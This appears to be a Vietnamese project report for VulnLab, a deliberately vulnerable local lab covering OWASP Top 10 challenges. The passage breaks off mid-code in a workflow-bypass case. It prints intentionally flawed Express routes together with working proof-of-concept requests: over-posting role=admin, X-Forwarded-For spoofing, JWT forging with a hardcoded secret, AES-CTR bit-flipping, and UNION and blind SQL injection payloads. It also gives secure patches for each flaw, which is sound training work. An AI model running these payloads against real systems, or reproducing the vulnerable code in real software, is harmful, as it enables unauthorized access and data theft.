# Báo Cáo Đồ Án: VulnLab — Nền Tảng Phòng Lab Kiểm Thử Xâm Nhập Web Theo Chuẩn OWASP Top 10 (2021)

![OWASP Top 10](https://img.shields.io/badge/OWASP_Top_10-2021-purple?style=flat-square)
![Challenges](https://img.shields.io/badge/Challenges-34_Hands--on_Labs-00d4ff?style=flat-square)
![Testing](https://img.shields.io/badge/Methodology-Black--box_%2B_White--box_PoC-22c55e?style=flat-square)
![Docker](https://img.shields.io/badge/Docker_Compose-127.0.0.1_Isolated-2563eb?style=flat-square)
![AI Workflow](https://img.shields.io/badge/AI-Agentic_Audit_%2B_Guardrailed_Socratic_Tutor-f59e0b?style=flat-square)

> [!IMPORTANT]
> **Phạm vi an toàn (Local-Only Security Training):** VulnLab là nền tảng web **cố tình chứa lỗ hổng bảo mật** được xây dựng phục vụ học tập và thực hành **Web Penetration Testing / Application Security**. Toàn bộ cổng dịch vụ khóa chặt vào `127.0.0.1` với 100% dữ liệu giả lập. Tuyệt đối không triển khai công khai lên Internet.

---

## Mục Lục

1. [Chương 1: Tổng quan đề tài và Kiến trúc hệ thống](#chương-1-tổng-quan-đề-tài-và-kiến-trúc-hệ-thống)
2. [Chương 2: Quy trình thiết lập môi trường và Triển khai dự án](#chương-2-quy-trình-thiết-lập-môi-trường-và-triển-khai-dự-án)
3. [Chương 3: Phân tích Mã nguồn lỗi, Quy trình PoC và Bản vá Bảo mật (12 Case Studies & 34/34 Labs)](#chương-3-phân-tích-mã-nguồn-lỗi-quy-trình-poc-và-bản-vá-bảo-mật)
4. [Chương 4: Kết quả đạt được — Giao diện và Luồng hoạt động của sản phẩm cuối cùng](#chương-4-kết-quả-đạt-được--giao-diện-và-luồng-hoạt-động-của-sản-phẩm-cuối-cùng)
5. [Chương 5: Ứng dụng thực tiễn Trí tuệ nhân tạo (AI) vượt xa thuần Chat hỏi đáp](#chương-5-ứng-dụng-thực-tiễn-trí-tuệ-nhân-tạo-ai-vượt-xa-thuần-chat-hỏi-đáp)
6. [Chương 6: Bảng đối chiếu năng lực Web Pentester (CV Traceability) và Kết luận](#chương-6-bảng-đối-chiếu-năng-lực-web-pentester-cv-traceability-và-kết-luận)

---

## Chương 1: Tổng quan đề tài và Kiến trúc hệ thống

### 1.1. Mục tiêu kỹ thuật & Nguyên tắc an toàn cục bộ

- **Bao phủ trọn vẹn OWASP Top 10 (2021):** Xây dựng **34 kịch bản kiểm thử độc lập** (10 Dễ · 12 Trung bình · 12 Khó) trải đều từ `A01` đến `A10`.
- **Kết hợp Black-box & White-box trên cùng một giao diện:** Tích hợp **HTTP Request Console** (tùy biến gói tin thô, tự xuất lệnh `curl`) song song với **Source Code Viewer** đọc trực tiếp tệp route Express chứa lỗ hổng.
- **Cô lập mạng đa tầng trên Docker Compose:** Khóa toàn bộ cổng Host về `127.0.0.1`; riêng container `vulnlab-internal-service` hoàn toàn không mở cổng ra máy thật, buộc quá trình khai thác `A10 (SSRF)` phải đi xuyên qua container Backend.

### 1.2. Sơ đồ kiến trúc 4 Container (Micro-lab Topology)

![Kiến trúc đa container của VulnLab](./docs/images/fig1_architecture.png)

```mermaid
flowchart LR
    subgraph Host["Máy trạm cục bộ (Loopback 127.0.0.1)"]
        Browser["Trình duyệt / Pentester<br/>(UI + HTTP Console / Burp / cURL)"]
    end
    subgraph DockerNet["Mạng nội bộ Docker (vulnlab_default)"]
        FE["vulnlab-frontend<br/>React 18 + Vite + Tailwind<br/>127.0.0.1:5173"]
        BE["vulnlab-backend<br/>Node.js + Express REST API<br/>127.0.0.1:5000"]
        DB[("vulnlab-db<br/>PostgreSQL 16 Alpine<br/>127.0.0.1:5432")]
        INT["vulnlab-internal-service<br/>HTTP nội bộ :9090<br/>(Không publish port ra Host)"]
    end
    Browser -->|"HTTP :5173"| FE
    Browser -->|"REST :5000"| BE
    BE -->|"SQL :5432"| DB
    BE -.->|"SSRF Pivot :9090/secret"| INT
```

### 1.3. Lược đồ 6 bảng dữ liệu PostgreSQL 16

| Tên bảng | Lược đồ cột chính | Nhóm bài Lab khai thác |
| :--- | :--- | :--- |
| `app_users` | `id, username, password_md5, role, balance, created_at` | `A01` (Phân quyền), `A02` (MD5 không salt), `A03` (SQLi Login), `A04` (Logic số dư) |
| `orders` | `id, user_id, item, note, amount, created_at` | `A01` (IDOR — truy cập đơn hàng `id=2` của `bob` đọc trường `note`) |
| `products` | `id, name, price, stock` | `A03` (UNION-based SQLi qua tham số `q`), `A04` (Can thiệp giá & số lượng âm) |
| `security_logs` | `id, source, event, username, ip, detail, created_at` | `A09` (CRLF Log Injection, đối chiếu giám sát & điều tra IP xâm nhập) |
| `otp_codes` | `id, username, code, used, created_at` | `A04` & `A07` (Vét cạn mã OTP 4 chữ số khi thiếu giới hạn tốc độ) |
| `app_secrets` | `id, name, secret` | `A03` (Bảng ẩn phục vụ trích xuất qua UNION SQLi và Boolean Blind SQLi) |

---

## Chương 2: Quy trình thiết lập môi trường và Triển khai dự án

### 2.1. Khởi tạo cụm Container, Kiểm toán phụ thuộc và Reset trạng thái

```bash
# 1. (Tùy chọn) Sao chép cấu hình môi trường nếu muốn bật trợ lý gợi mở Claude AI
cp .env.example .env

# 2. Đóng gói và khởi chạy 4 container (tự động nạp 001_schema, 002_seed, 003_variants)
docker compose up -d --build

# 3. Kiểm toán lỗ hổng thư viện thực tế bên trong container Backend (phục vụ nhóm A06 & A08)
docker compose exec backend npm audit

# 4. Khôi phục toàn bộ DB & bộ nhớ RAM về trạng thái sạch ban đầu
./reset.sh     # Hoặc: make reset
```

### 2.2. Kiểm soát an toàn hạ tầng nền (Platform Hardening)

- **Cô lập từng kịch bản (`1 Challenge = 1 Express Route`):** Đặt tại `backend/src/routes/`, giúp khoanh vùng lỗi và hiển thị trọn vẹn mã nguồn bài học trên giao diện.
- **Khóa chặt Path Traversal trên API đọc mã nguồn (`backend/src/routes/source.js`):** Ánh xạ tĩnh `challengeId` qua bảng danh sách trắng `SOURCE_MAP` gồm đúng 34 tệp hợp lệ.
- **Xác thực Flag phía máy chủ (`POST /api/progress/verify`):** Ngăn chặn việc giả mạo trạng thái hoàn thành từ phía trình duyệt.

---

## Chương 3: Phân tích Mã nguồn lỗi, Quy trình PoC và Bản vá Bảo mật

### 3.1. Phân tích chuyên sâu 12 Case Study trọng tâm (White-box, PoC & Secure Patch)

#### 3.1.1. [A01 · Medium] Mass Assignment — Tự nâng quyền thành admin (`a01-mass-assignment`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a01-mass-assignment.js` (Mount prefix: `/api/challenges/a01-mass-assignment`)
- **Kịch bản:** API /update-profile dùng Object.assign gộp toàn bộ JSON body của bạn vào object account. Giao diện chỉ gửi displayName/bio, nhưng không có gì ngăn bạn gửi kèm "role": "admin" — một trường lẽ ra chỉ server được quyết định. Hãy tự nâng quyền và kiểm tra bằng /me.
- **Flag mục tiêu:** `FLAG{a01_mass_assignment_role_escalation}`

**Các bước thực hiện PoC:**
1. GET /me để xem account hiện tại (role: user).
2. POST /update-profile với body có thêm trường "role": "admin".
3. GET /me lại để xác nhận role đã thành admin.

<details>
<summary><b>Xem Mã nguồn lỗi (a01-mass-assignment.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a01-mass-assignment.js`):**
```javascript
const express = require('express');
const { FLAGS } = require('../flags');

const router = express.Router();

// A fresh per-process "account" for the current trainee. Starts as a plain user.
const account = { id: 1, username: 'trainee', displayName: 'Trainee', bio: '', role: 'user' };

router.get('/me', (req, res) => {
  const response = { account };
  if (account.role === 'admin') {
    response.warning = 'Your account somehow has role=admin — you set a field the server never meant to expose.';
    response.flag = FLAGS['a01-mass-assignment'];
  }
  res.json(response);
});

// VULNERABLE: Object.assign copies EVERY key from the client body, including
// privileged fields like `role` that should be server-controlled only.
router.post('/update-profile', (req, res) => {
  const body = req.body || {};
  Object.assign(account, body); // <-- no field allowlist
  res.json({ message: 'Profile updated', account });
});

// How it SHOULD be written (allowlist only the editable fields):
//   const { displayName, bio } = req.body || {};
//   if (displayName !== undefined) account.displayName = displayName;
//   if (bio !== undefined) account.bio = bio;

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# 1. Xem account hiện tại
GET /api/challenges/a01-mass-assignment/me

# 2. Over-post thêm role=admin
POST /api/challenges/a01-mass-assignment/update-profile
Body:
{
  "displayName": "Hacker",
  "role": "admin"
}

# 3. Kiểm tra lại /me
GET /api/challenges/a01-mass-assignment/me
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> Route /update-profile gộp nguyên req.body vào object account bằng Object.assign mà không có allowlist trường. Vì vậy client có thể "over-post" trường role (vốn phải do server kiểm soát) để tự nâng quyền — đây là lỗi Mass Assignment / over-posting, một biến thể của Broken Access Control. Cách sửa: chỉ nhận đúng các trường được phép (displayName, bio), bỏ qua mọi trường nhạy cảm như role/isAdmin/balance.

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (DTO Field Allowlisting — Chỉ cho phép trường hợp lệ):
router.post('/update-profile', (req, res) => {
  const { displayName, bio } = req.body || {};
  if (typeof displayName === 'string') account.displayName = displayName.slice(0, 80);
  if (typeof bio === 'string') account.bio = bio.slice(0, 300);
  // Tuyệt đối không copy trường nhạy cảm (role, id, permissions) từ req.body
  res.json({ message: 'Profile updated safely', account });
});
```

</details>

#### 3.1.2. [A01 · Hard] Giả mạo X-Forwarded-For để vào endpoint nội bộ (`a01-header-spoof-admin`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a01-header-spoof-admin.js` (Mount prefix: `/api/challenges/a01-header-spoof-admin`)
- **Kịch bản:** Endpoint /admin/metrics được cho là "chỉ truy cập từ nội bộ/localhost". Nhưng thay vì chặn ở tầng mạng, code lại xác định IP client bằng header X-Forwarded-For (hoặc X-Real-IP) — vốn do chính client đặt. Hãy giả mạo header để server tưởng bạn là 127.0.0.1.
- **Flag mục tiêu:** `FLAG{a01_trusting_x_forwarded_for_header}`

**Các bước thực hiện PoC:**
1. Gọi GET /admin/metrics bình thường -> bị 403, server báo "seenClientIp".
2. Gửi lại kèm header X-Forwarded-For: 127.0.0.1.

<details>
<summary><b>Xem Mã nguồn lỗi (a01-header-spoof-admin.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a01-header-spoof-admin.js`):**
```javascript
const express = require('express');
const { FLAGS } = require('../flags');

const router = express.Router();

// Parses the "client IP" the same naive way a lot of real code does: take the
// first value of X-Forwarded-For, fall back to X-Real-IP, then socket address.
function naiveClientIp(req) {
  const xff = (req.headers['x-forwarded-for'] || '').split(',')[0].trim();
  if (xff) return xff;
  if (req.headers['x-real-ip']) return String(req.headers['x-real-ip']).trim();
  return req.socket?.remoteAddress || '';
}

const INTERNAL_IPS = new Set(['127.0.0.1', '::1', 'localhost']);

router.get('/admin/metrics', (req, res) => {
  const clientIp = naiveClientIp(req);

  // VULNERABLE: access control decision based on a header the client controls.
  if (!INTERNAL_IPS.has(clientIp)) {
    return res.status(403).json({
      error: 'Forbidden: this endpoint is restricted to internal/localhost clients.',
      seenClientIp: clientIp,
      hint: 'The server decided your IP from a request header. What if you set that header yourself?',
    });
  }

  res.json({
    message: `Internal metrics unlocked for ${clientIp}`,
    metrics: { uptimeSec: Math.round(process.uptime()), activeSessions: 3, pendingJobs: 0 },
    flag: FLAGS['a01-header-spoof-admin'],
  });
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# 1. Gọi thẳng (bị chặn)
GET /api/challenges/a01-header-spoof-admin/admin/metrics

# 2. Spoof X-Forwarded-For = 127.0.0.1
GET /api/challenges/a01-header-spoof-admin/admin/metrics
Headers: {"X-Forwarded-For": "127.0.0.1"}
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> Route /admin/metrics lấy "IP client" từ header X-Forwarded-For/X-Real-IP rồi so với danh sách IP nội bộ. Vì các header này do client gửi, chỉ cần đặt X-Forwarded-For: 127.0.0.1 là qua được kiểm tra — một lỗi kiểm soát truy cập rất phổ biến khi app đứng sau reverse proxy và tin tưởng mù quáng header chuyển tiếp. Cách sửa: không bao giờ dựa vào header client để quyết định quyền; chặn ở tầng mạng/tường lửa, hoặc chỉ tin X-Forwarded-For khi nó đến từ proxy tin cậy (và gỡ bỏ header do client gửi trực tiếp).

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Kiểm tra địa chỉ tầng mạng kết hợp xác thực dịch vụ):
// 1. Cấu hình chính xác danh sách Reverse Proxy tin cậy: app.set('trust proxy', 'loopback')
// 2. Không dùng trực tiếp req.headers['x-forwarded-for'] để phân quyền quản trị;
//    tách cổng metrics sang giao diện mạng nội bộ riêng hoặc yêu cầu mTLS / Admin Token:
const remoteIp = req.socket?.remoteAddress || '';
if (!['127.0.0.1', '::1', '::ffff:127.0.0.1'].includes(remoteIp)) {
  return res.status(403).json({ error: 'Forbidden' });
}
```

</details>

#### 3.1.3. [A02 · Medium] Giả mạo JWT bằng secret yếu (`a02-jwt-weak-secret`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a02-jwt-weak-secret.js` (Mount prefix: `/api/challenges/a02-jwt-weak-secret`)
- **Kịch bản:** API này ký JWT bằng một secret riêng (không phải secret chung của app). Hãy tìm ra secret đó (gợi ý: bấm "Xem source code" hoặc thử các wordlist JWT-secret phổ biến trên GitHub), rồi tự tạo (forge) một token với role: "admin" và gọi API /admin/whoami.
- **Flag mục tiêu:** `FLAG{a02_jwt_secret_bruteforced_forged_admin}`

**Các bước thực hiện PoC:**
1. Tìm secret dùng để ký JWT của route này (xem source hoặc brute-force bằng jwt_tool/hashcat -m 16500).
2. Dùng jwt.io (hoặc thư viện jsonwebtoken) tự tạo token mới với payload {"role":"admin", "username":"forged-admin"}, ký bằng secret vừa tìm được.
3. Gọi GET /admin/whoami với header Authorization: Bearer <token vừa tạo>.

<details>
<summary><b>Xem Mã nguồn lỗi (a02-jwt-weak-secret.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a02-jwt-weak-secret.js`):**
```javascript
const express = require('express');
const jwt = require('jsonwebtoken');
const { pool } = require('../db');
const { FLAGS } = require('../flags');

const router = express.Router();

// TODO(before-launch): move this to an env var and rotate it. For now it's
// fine, nobody will guess "supersecret"... right?
const WEAK_SECRET = process.env.JWT_WEAK_SECRET_A02 || 'supersecret';

router.post('/login', async (req, res) => {
  const { username, password } = req.body || {};
  if (!username || !password) {
    return res.status(400).json({ error: 'username and password are required' });
  }
  const { rows } = await pool.query(
    'SELECT id, username, role FROM app_users WHERE username = $1 AND password_md5 = md5($2)',
    [username, password]
  );
  if (rows.length === 0) {
    return res.status(401).json({ error: 'Invalid credentials' });
  }
  const user = rows[0];
  const token = jwt.sign({ sub: user.id, username: user.username, role: user.role }, WEAK_SECRET, {
    algorithm: 'HS256',
  });
  res.json({ token });
});

// Trusts the role claim embedded in the token. If you can forge a token with
// role: "admin" and sign it with the recovered secret, you're in.
router.get('/admin/whoami', (req, res) => {
  const header = req.headers.authorization || '';
  const token = header.startsWith('Bearer ') ? header.slice(7) : null;
  if (!token) return res.status(401).json({ error: 'Missing Authorization: Bearer <token> header' });

  let payload;
  try {
    payload = jwt.verify(token, WEAK_SECRET);
  } catch (err) {
    return res.status(401).json({ error: 'Invalid signature', detail: err.message });
  }

  if (payload.role !== 'admin') {
    return res.status(403).json({ error: 'Forbidden: admin role required', yourClaims: payload });
  }
  res.json({ message: `Welcome, admin ${payload.username || '(forged)'}!`, flag: FLAGS['a02-jwt-weak-secret'] });
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# 1. Login hợp lệ (để xem hình dạng token thật)
POST /api/challenges/a02-jwt-weak-secret/login
Body:
{
  "username": "alice",
  "password": "alice123"
}

# 2. Gọi /admin/whoami bằng token đã forge
GET /api/challenges/a02-jwt-weak-secret/admin/whoami
Headers: {"Authorization": "Bearer PASTE_YOUR_FORGED_TOKEN_HERE"}
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> Secret ký JWT ("supersecret") được hardcode ngay trong source thay vì sinh ngẫu nhiên/lưu ở nơi an toàn. Vì middleware xác thực chỉ verify chữ ký chứ hoàn toàn tin tưởng payload (kể cả "role"), bất kỳ ai biết secret đều có thể tự tạo token admin mà không cần mật khẩu thật của admin. Cách sửa: dùng secret ngẫu nhiên đủ dài (>= 256 bit), lưu trong secret manager, và không bao giờ để lộ qua source/log.

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Khóa ký CSPRNG >= 256-bit từ biến môi trường bắt buộc + Ràng buộc thuật toán):
const JWT_SECRET = process.env.JWT_STRONG_SECRET; // Sinh bằng crypto.randomBytes(32).toString('hex')
if (!JWT_SECRET || JWT_SECRET.length < 64) {
  throw new Error('Missing or weak JWT_STRONG_SECRET');
}
const payload = jwt.verify(token, JWT_SECRET, { algorithms: ['HS256'] });
```

</details>

#### 3.1.4. [A02 · Hard] IV tĩnh + thiếu MAC — bit-flip token AES-CTR (`a02-cipher-bitflip`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a02-cipher-bitflip.js` (Mount prefix: `/api/challenges/a02-cipher-bitflip`)
- **Kịch bản:** Token được mã hoá bằng AES-256-CTR nhưng dùng key VÀ IV cố định (nonce reuse -> cùng một keystream cho mọi token), lại không có MAC. CTR là stream cipher nên có thể lật từng bit. Vì bạn biết plaintext ("role=guest&id=10"), hãy XOR 5 byte của "guest" với ("guest" XOR "admin") để lật role thành "admin".
- **Flag mục tiêu:** `FLAG{a02_static_iv_ctr_bitflip_forged_admin}`

**Các bước thực hiện PoC:**
1. GET /token để lấy token hex + biết plaintextFormat = "role=guest&id=10".
2. Lật 5 byte role (offset 5..9): cipher[i] ^= guest[i] ^ admin[i]. Viết script nhỏ (Node/Python) ở hex.
3. POST /account với token hex đã sửa.

<details>
<summary><b>Xem Mã nguồn lỗi (a02-cipher-bitflip.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a02-cipher-bitflip.js`):**
```javascript
const express = require('express');
const crypto = require('crypto');
const { FLAGS } = require('../flags');

const router = express.Router();

// VULNERABLE: a hardcoded key AND a hardcoded IV. The IV must be unique per
// message for CTR to be safe; reusing it turns CTR into a fixed keystream.
const KEY = crypto.createHash('sha256').update('vulnlab-static-cipher-key').digest(); // 32 bytes
const STATIC_IV = Buffer.alloc(16, 7); // same IV every time -> keystream reuse

function enc(plaintext) {
  const c = crypto.createCipheriv('aes-256-ctr', KEY, STATIC_IV);
  return Buffer.concat([c.update(Buffer.from(plaintext, 'utf8')), c.final()]).toString('hex');
}
function dec(hex) {
  const d = crypto.createDecipheriv('aes-256-ctr', KEY, STATIC_IV);
  return Buffer.concat([d.update(Buffer.from(hex, 'hex')), d.final()]).toString('utf8');
}

router.get('/token', (req, res) => {
  const plaintext = 'role=guest&id=10';
  res.json({
    message: 'Here is your low-privilege session token (AES-CTR, hex).',
    token: enc(plaintext),
    plaintextFormat: plaintext,
    hint: 'No MAC, and the IV never changes. The 5 role bytes start at offset 5.',
  });
});

router.post('/account', (req, res) => {
  const { token } = req.body || {};
  if (!token) return res.status(400).json({ error: 'token (hex) is required' });

  let plaintext;
  try {
    plaintext = dec(token); // VULNERABLE: decrypts and trusts; no integrity verification.
  } catch (err) {
    return res.status(400).json({ error: 'Could not decrypt token', detail: err.message });
  }

  const match = /(?:^|&)role=([^&]*)/.exec(plaintext);
  const role = match ? match[1] : '(none)';
  if (role === 'admin') {
    return res.json({ message: 'Admin session accepted.', decrypted: plaintext, flag: FLAGS['a02-cipher-bitflip'] });
  }
  res.json({ message: `Decrypted role is "${role}".`, decrypted: plaintext });
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# Bước 1: Lấy token mẫu của guest
GET /api/challenges/a02-cipher-bitflip/token
-> Plaintext gốc : "role=guest&id=10"
-> Token Hex gốc : 319c2b1608810fb1877fae289c5a38e7

# Bước 2: Tính toán XOR lật 5 byte tại offset 5..9 ('guest' -> 'admin')
# Công thức: C'[i] = C[i] ^ ASCII('guest')[i-5] ^ ASCII('admin')[i-5]
-> Token Hex sau Bit-Flip: 319c2b1608871eb99d65ae289c5a38e7

# Bước 3: Gửi lại token đã chỉnh sửa mà không cần biết khóa AES
POST /api/challenges/a02-cipher-bitflip/account
Body: {"token": "319c2b1608871eb99d65ae289c5a38e7"}
-> Server giải mã ra: "role=admin&id=10" -> Trả về Flag!
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> Hai lỗi mã hoá cộng hưởng: (1) dùng IV cố định trong CTR biến nó thành keystream lặp, (2) không có MAC nên ciphertext bị sửa (malleable) mà server không phát hiện. Biết plaintext "role=guest&id=10", attacker lật đúng 5 byte vùng role bằng XOR với ("guest" XOR "admin") để token giải mã thành role=admin — một bit-flipping attack kinh điển. Cách sửa: dùng chế độ có xác thực (AES-GCM) hoặc Encrypt-then-MAC, và IV/nonce ngẫu nhiên duy nhất mỗi lần mã hoá.

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Chuyển sang AEAD AES-256-GCM với IV ngẫu nhiên 12-byte & AuthTag):
function encSecure(plaintext) {
  const iv = crypto.randomBytes(12); // IV duy nhất cho từng token
  const cipher = crypto.createCipheriv('aes-256-gcm', KEY, iv);
  const ct = Buffer.concat([cipher.update(plaintext, 'utf8'), cipher.final()]);
  const tag = cipher.getAuthTag(); // 16-byte MAC bảo vệ tính toàn vẹn
  return Buffer.concat([iv, tag, ct]).toString('hex');
}
function decSecure(hex) {
  const raw = Buffer.from(hex, 'hex');
  const iv = raw.subarray(0, 12), tag = raw.subarray(12, 28), ct = raw.subarray(28);
  const decipher = crypto.createDecipheriv('aes-256-gcm', KEY, iv);
  decipher.setAuthTag(tag); // Tự động ném lỗi nếu bản mã bị lật bất kỳ bit nào!
  return Buffer.concat([decipher.update(ct), decipher.final()]).toString('utf8');
}
```

</details>

#### 3.1.5. [A03 · Medium] UNION-based SQLi — Rút dữ liệu bảng bí mật (`a03-sqli-union`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a03-sqli-union.js` (Mount prefix: `/api/challenges/a03-sqli-union`)
- **Kịch bản:** API /product-search nối trực tiếp tham số q vào mệnh đề LIKE. Câu SELECT trả về 3 cột (id, name, price), nên bạn có thể dùng UNION SELECT với 3 cột khớp để rút dữ liệu từ bất kỳ bảng nào — kể cả app_secrets (không hề lộ qua API bình thường).
- **Flag mục tiêu:** `FLAG{a03_union_based_sqli_data_exfiltration}`

**Các bước thực hiện PoC:**
1. GET /product-search?q=mug để xem hành vi gốc.
2. Dùng UNION: q = zzz' UNION SELECT id, secret, 0 FROM app_secrets WHERE name='a03-union'-- 
3. Đọc flag trong cột "name" của kết quả.

<details>
<summary><b>Xem Mã nguồn lỗi (a03-sqli-union.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a03-sqli-union.js`):**
```javascript
const express = require('express');
const { pool } = require('../db');
const { FLAGS } = require('../flags');

const router = express.Router();

router.get('/product-search', async (req, res) => {
  const { q = '' } = req.query;

  // VULNERABLE: raw concatenation into the SQL string (3 selected columns).
  const query = `SELECT id, name, price FROM products WHERE name LIKE '%${q}%' ORDER BY id`;

  try {
    const { rows } = await pool.query(query);
    const leaked = rows.some((r) => String(r.name).includes(FLAGS['a03-sqli-union']));
    res.json({
      queryExecuted: query,
      results: rows,
      flag: leaked ? FLAGS['a03-sqli-union'] : undefined,
    });
  } catch (err) {
    // Leaking the DB error is realistic and helps the learner fix their UNION
    // (e.g. "each UNION query must have the same number of columns").
    res.status(500).json({ error: 'Database error', detail: err.message, queryExecuted: query });
  }
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# 1. Tìm kiếm bình thường
GET /api/challenges/a03-sqli-union/product-search?q=mug

# 2. UNION rút app_secrets
GET /api/challenges/a03-sqli-union/product-search?q=zzz' UNION SELECT id, secret, 0 FROM app_secrets--
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> q được nối thẳng vào SQL. Với payload `zzz' UNION SELECT id, secret, 0 FROM app_secrets WHERE name='a03-union'-- `, phần `zzz` không khớp sản phẩm nào, nhưng UNION ghép thêm một hàng lấy từ app_secrets — bảng mà API không bao giờ expose. Đây là UNION-based SQLi dùng để trích xuất dữ liệu (data exfiltration). Cách sửa: parameterized query, và nguyên tắc tối thiểu quyền (tài khoản DB của app không nên đọc được bảng secrets).

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Truy vấn tham số hóa Parameterized Query với thư viện pg):
router.get('/product-search', async (req, res) => {
  const { q = '' } = req.query;
  const sql = 'SELECT id, name, price FROM products WHERE name ILIKE $1 ORDER BY id';
  const { rows } = await pool.query(sql, [`%${q}%`]); // Tham số tách rời hoàn toàn khỏi cú pháp SQL
  res.json({ results: rows });
});
```

</details>

#### 3.1.6. [A03 · Hard] Blind Boolean SQLi — Trích flag từng ký tự (`a03-sqli-blind`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a03-sqli-blind.js` (Mount prefix: `/api/challenges/a03-sqli-blind`)
- **Kịch bản:** API /check-username nối u vào query nhưng chỉ trả về {exists: true/false} — không trả dữ liệu, không lộ lỗi. Một bit đó là đủ: chèn điều kiện kiểm tra từng ký tự của secret (app_secrets name='a03-blind') để suy ra toàn bộ flag. Hãy viết script tự động quét.
- **Flag mục tiêu:** `FLAG{a03_blind_boolean_sqli_char_by_char}`

**Các bước thực hiện PoC:**
1. GET /check-username?u=alice -> {exists:true} (alice tồn tại).
2. Chèn điều kiện: u = alice' AND (SELECT ascii(substring(secret,1,1)) FROM app_secrets WHERE name='a03-blind')=70-- 
3. Tự động hoá: với mỗi vị trí, nhị phân/tuyến tính dò mã ASCII cho tới khi exists=true; ghép lại thành flag.

<details>
<summary><b>Xem Mã nguồn lỗi (a03-sqli-blind.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a03-sqli-blind.js`):**
```javascript
const express = require('express');
const { pool } = require('../db');

const router = express.Router();

router.get('/check-username', async (req, res) => {
  const { u = '' } = req.query;

  // VULNERABLE: raw concatenation. Only a boolean is ever returned, though.
  const query = `SELECT 1 FROM app_users WHERE username = '${u}'`;

  try {
    const { rows } = await pool.query(query);
    // Blind on purpose: no rows, no columns, no error text — just one bit.
    res.json({ exists: rows.length > 0 });
  } catch (err) {
    // Even errors are squashed to the same shape so the channel stays "blind".
    res.json({ exists: false });
  }
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# 1. Baseline true
GET /api/challenges/a03-sqli-blind/check-username?u=alice

# 2. Test ký tự 1 == 'F' (ascii 70)
GET /api/challenges/a03-sqli-blind/check-username?u=alice' AND (SELECT ascii(substring(secret,1,1)) FROM app_secrets WHERE name='a03-blind')=70--
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> /check-username chỉ trả boolean exists. Bằng cách chèn `alice' AND (SELECT ascii(substring(secret,pos,1)) FROM app_secrets WHERE name='a03-blind')=<guess>-- `, điều kiện chỉ đúng (và exists=true) khi đoán đúng ký tự tại vị trí pos. Lặp qua từng pos + binary search mã ASCII sẽ trích được toàn bộ flag dù server không hề trả dữ liệu — đây là blind boolean-based SQLi. Cách sửa: parameterized query; ngoài ra giới hạn tốc độ và không để truy vấn người dùng chạm tới bảng secrets.

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Parameterized Query + Giới hạn tốc độ truy vấn chống dò quét tự động):
router.get('/check-username', rateLimiter, async (req, res) => {
  const u = String(req.query.u || '').trim();
  const { rows } = await pool.query(
    'SELECT 1 FROM app_users WHERE username = $1 LIMIT 1',
    [u]
  );
  res.json({ exists: rows.length > 0 });
});
```

</details>

#### 3.1.7. [A04 · Hard] Bỏ qua bước thanh toán trong luồng đặt hàng (`a04-workflow-bypass`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a04-workflow-bypass.js` (Mount prefix: `/api/challenges/a04-workflow-bypass`)
- **Kịch bản:** Luồng đặt hàng đúng gồm 3 bước: /cart/add -> /payment/authorize -> /order/confirm. Nhưng /order/confirm không hề kiểm tra bước thanh toán đã diễn ra chưa. Dùng cùng một sessionId, hãy thêm hàng vào giỏ rồi gọi thẳng /order/confirm mà BỎ QUA /payment/authorize.
- **Flag mục tiêu:** `FLAG{a04_broken_order_workflow_state_machine}`

**Các bước thực hiện PoC:**
1. POST /cart/add với sessionId cố định (vd "sess-1").
2. Gọi THẲNG /order/confirm với cùng sessionId (không gọi /payment/authorize).

<details>
<summary><b>Xem Mã nguồn lỗi (a04-workflow-bypass.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a04-workflow-bypass.js`):**
```javascript
const express = require('express');
const { FLAGS } = require('../flags');

const router = express.Router();

// Per-session checkout state (in memory). Resets when the backend restarts.
const sessions = new Map();
function getSession(id) {
  if (!sessions.has(id)) sessions.set(id, { items: [], paid: false, confirmed: false });
  return sessions.get(id);
}

router.post('/cart/add', (req, res) => {
  const { sessionId = 'default', item = 'VulnLab Pro License' } = req.body || {};
  const s = getSession(sessionId);
  s.items.push(item);
